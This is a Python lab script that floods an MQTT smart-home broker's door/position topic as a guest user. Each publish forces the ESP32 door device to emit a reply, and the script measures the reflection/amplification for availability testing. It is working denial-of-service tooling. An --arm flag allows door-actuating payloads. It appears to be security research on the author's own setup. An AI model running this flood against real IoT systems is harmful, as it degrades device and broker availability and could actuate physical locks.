#!/usr/bin/env python3
"""command_amplification.py — LAB USE ONLY. attack1 (availability), AMPLIFICATION.

Finding (reflection / amplification): the one write a guest is granted —
publish to smarthome/door/position — forces the door device to emit a
smarthome/door/info message for EVERY publish it receives. Even an *invalid*
payload makes the firmware reply {"event":"invalid_command"} on door/info
(firmware/esp32-clients/src/devices/door.cpp, doorOnMessage()). The broker then
fans that one door/info message out to EVERY door/info subscriber (owner,
viewer, guest). So a single tiny inbound publish becomes:

    1 small request  ->  the ESP32 does work + uplinks one ~90-byte JSON
                      ->  the broker delivers that to N subscribers.

A small, cheap, guest-authorised publish is thus amplified into device CPU/
radio load and N-way broker egress — availability damage with none of the
volume of a raw flood. This complements the other attack1 vectors (connection
exhaustion, oversized/retained floods, slow reader) with a *leverage* vector.

STRUCTURAL SAFETY: the default payload is a benign INVALID token ("PING"), so
the firmware's changeState() is never reached (it only fires on an exact "OPEN"
/ "CLOSED", door.cpp L294-L308). This tool therefore CANNOT actuate the door or
trip the alarm by construction — it only provokes invalid_command replies.
Sending a real "OPEN"/"CLOSED" would actuate, so those are refused unless --arm
is given (and are never needed for the amplification effect).

Measurement: subscribes to door/info (which the guest may read) and counts
requests sent vs. door/info responses observed, reporting the observed
amplification (response bytes / request bytes) and the post-flood drain time as
a saturation signal. Pair with broker_monitor.sh for the server-side picture.

Attacker model: authenticated guest, on-LAN, no TLS break, not admin — see
scripts/availability/MODEL.md. Password: $MQTT_GUEST_PASSWORD or prompted; never
stored.

Usage:
  python3 command_amplification.py                         # 20 msg/s for 15 s
  python3 command_amplification.py --rate 50 --duration 30
  python3 command_amplification.py --count 500             # fixed number
"""

import argparse
import getpass
import json
import os
import ssl
import sys
import threading
import time
from datetime import datetime

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP   = "192.168.0.16"
HOSTNAME    = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT        = 8883
USER        = "guest"
CA_FILE     = os.path.expanduser("~/mqtt-ca/ca.crt")

SUB_TOPIC   = "smarthome/door/info"       # the forced response lands here
PUB_TOPIC   = "smarthome/door/position"   # the one write guest is allowed
SUB_QOS     = 1    # subscribe reliably so we can count the reflected responses
PUB_QOS     = 0    # publish fire-and-forget: the most aggressive flood rate
SAFE_PAYLOAD = "PING"   # invalid on purpose -> invalid_command, never actuates


def get_password():
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")


def make_client(cid, password):
    """paho MQTT 3.1.1 client with TLS + auth."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(USER, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


# ── PREFLIGHT (verify-once, MQTT 3.1.1: CONNACK + SUBACK, publish noted) ──
def preflight(password, sub_topic, pub_topic):
    state = {"conn": None, "sub": None}
    ev = {"conn": threading.Event(), "sub": threading.Event()}

    def on_connect(client, userdata, flags, reason_code, properties):
        state["conn"] = reason_code
        ev["conn"].set()

    def on_subscribe(client, userdata, mid, reason_codes, properties):
        state["sub"] = reason_codes[0]
        ev["sub"].set()

    c = make_client("preflight", password)
    c.on_connect = on_connect
    c.on_subscribe = on_subscribe
    try:
        c.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return False
    c.loop_start()
    try:
        if not ev["conn"].wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}",
                  file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).",
              file=sys.stderr, flush=True)
        c.subscribe(sub_topic, qos=SUB_QOS)
        if not ev["sub"].wait(10):
            print(f"[preflight] no SUBACK for {sub_topic}", file=sys.stderr, flush=True)
            return False
        if state["sub"].is_failure:
            print(f"[preflight] NOT authorized to subscribe {sub_topic}: "
                  f"{state['sub']}", file=sys.stderr, flush=True)
            return False
        print(f"[preflight] subscribe {sub_topic} authorized ({state['sub']}).",
              file=sys.stderr, flush=True)
        print(f"[preflight] NOTE (MQTT 3.1.1): cannot confirm publish "
              f"authorization to {pub_topic}; the door/info responses we observe "
              f"are the proof the publishes were accepted and reflected.",
              file=sys.stderr, flush=True)
        return True
    finally:
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass


# ── MEASUREMENT ───────────────────────────────────────────────────────────
stats = {
    "sent": 0, "sent_bytes": 0,
    "recv": 0, "recv_bytes": 0,
    "last_recv": 0.0,
    "lock": threading.Lock(),
}


def on_message(client, userdata, msg):
    with stats["lock"]:
        stats["recv"] += 1
        stats["recv_bytes"] += len(msg.payload)
        stats["last_recv"] = time.monotonic()


# ── FLOOD ─────────────────────────────────────────────────────────────────
def flood(c, payload, rate, count):
    """Send `count` publishes of `payload` to PUB_TOPIC, paced at `rate`/s."""
    interval = 1.0 / rate if rate > 0 else 0.0
    pbytes = len(payload.encode("utf-8"))
    start = time.monotonic()
    next_report = start + 1.0
    i = 0
    while i < count:
        c.publish(PUB_TOPIC, payload, qos=PUB_QOS)
        with stats["lock"]:
            stats["sent"] += 1
            stats["sent_bytes"] += pbytes
        i += 1
        if interval:
            # Pace to the target rate without drifting.
            target = start + i * interval
            slack = target - time.monotonic()
            if slack > 0:
                time.sleep(slack)
        now = time.monotonic()
        if now >= next_report:
            with stats["lock"]:
                s, r = stats["sent"], stats["recv"]
            print(f"  t+{now - start:4.0f}s  sent={s:<6} door/info responses={r:<6} "
                  f"(reflecting {r}/{s})", file=sys.stderr, flush=True)
            next_report = now + 1.0
    return time.monotonic() - start


def drain(seconds=3.0):
    """Keep reading door/info briefly after the flood to catch the backlog."""
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        time.sleep(0.2)


def summary(flood_secs):
    with stats["lock"]:
        s, sb = stats["sent"], stats["sent_bytes"]
        r, rb = stats["recv"], stats["recv_bytes"]
        last = stats["last_recv"]
    print("=" * 60, file=sys.stderr, flush=True)
    print(" AMPLIFICATION RESULT", file=sys.stderr, flush=True)
    print(f"   requests sent    : {s}  ({sb} payload bytes, ~{sb / max(s,1):.0f} B each)",
          file=sys.stderr, flush=True)
    print(f"   door/info replies: {r}  ({rb} bytes, ~{rb / max(r,1):.0f} B each)",
          file=sys.stderr, flush=True)
    if s:
        print(f"   reflection ratio : {r / s:.2f} door/info messages forced per request",
              file=sys.stderr, flush=True)
    if sb:
        print(f"   observed byte amp: {rb / sb:.1f}x (response bytes / request bytes, "
              f"ONE subscriber — our own copy)", file=sys.stderr, flush=True)
    print("   broker egress    : each reply is ALSO fanned out to every other "
          "door/info subscriber (owner, viewer) — multiply the byte amp by the "
          "subscriber count for true broker load.", file=sys.stderr, flush=True)
    print("   device load      : the ESP32 was forced to build+publish one "
          "door/info per request (CPU + radio).", file=sys.stderr, flush=True)
    if flood_secs > 0:
        print(f"   send throughput  : {s / flood_secs:.0f} req/s over {flood_secs:.1f}s",
              file=sys.stderr, flush=True)
    print("=" * 60, file=sys.stderr, flush=True)


# ── MAIN ────────────────────────────────────────────────────────────────
def parse_args():
    p = argparse.ArgumentParser(
        description="attack1 availability: amplification/reflection via door/position -> door/info")
    p.add_argument("--rate", type=float, default=20.0,
                   help="publishes per second (default 20; 0 = as fast as possible)")
    p.add_argument("--duration", type=float, default=15.0,
                   help="seconds to flood (default 15; ignored if --count is set)")
    p.add_argument("--count", type=int, default=None,
                   help="exact number of publishes (overrides --duration)")
    p.add_argument("--payload", default=SAFE_PAYLOAD,
                   help=f"payload to send (default {SAFE_PAYLOAD!r}, invalid on "
                        f"purpose so it never actuates the door)")
    p.add_argument("--arm", action="store_true",
                   help="allow a state-changing payload (OPEN/CLOSED); not needed "
                        "for amplification and refused without this flag")
    return p.parse_args()


if __name__ == "__main__":
    args = parse_args()
    password = get_password()

    count = args.count if args.count is not None else max(1, int(args.rate * args.duration))

    print("=" * 60, file=sys.stderr, flush=True)
    print(" attack1/availability — command amplification (reflection)", file=sys.stderr, flush=True)
    print(f" Target : {BROKER_IP} (as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" Flood  : {PUB_TOPIC} <- {args.payload!r}   measure via {SUB_TOPIC}", file=sys.stderr, flush=True)
    print(f" Plan   : {count} publishes @ {args.rate} msg/s (QoS {PUB_QOS})", file=sys.stderr, flush=True)
    print("=" * 60, file=sys.stderr, flush=True)

    if args.payload in ("OPEN", "CLOSED") and not args.arm:
        print(f"[refused] payload {args.payload!r} would actuate the door; "
              f"amplification does not need it. Use the default invalid payload, "
              f"or pass --arm to override.", file=sys.stderr, flush=True)
        sys.exit(2)

    if not preflight(password, SUB_TOPIC, PUB_TOPIC):
        print("[ABORT] Fix network / cert / credentials / ACLs.", file=sys.stderr, flush=True)
        sys.exit(1)

    c = make_client("", password)
    c.on_message = on_message
    c.connect(HOSTNAME, PORT, keepalive=60)
    c.subscribe(SUB_TOPIC, qos=SUB_QOS)
    c.loop_start()

    print(f"[flood] sending {count} x {args.payload!r} to {PUB_TOPIC}...",
          file=sys.stderr, flush=True)
    try:
        secs = flood(c, args.payload, args.rate, count)
        print("[flood] done; draining door/info backlog for 3s...",
              file=sys.stderr, flush=True)
        drain(3.0)
    except KeyboardInterrupt:
        secs = 0.0
        print("\n[!] interrupted.", file=sys.stderr, flush=True)

    summary(secs)

    try:
        c.loop_stop()
        c.disconnect()
    except Exception:
        pass
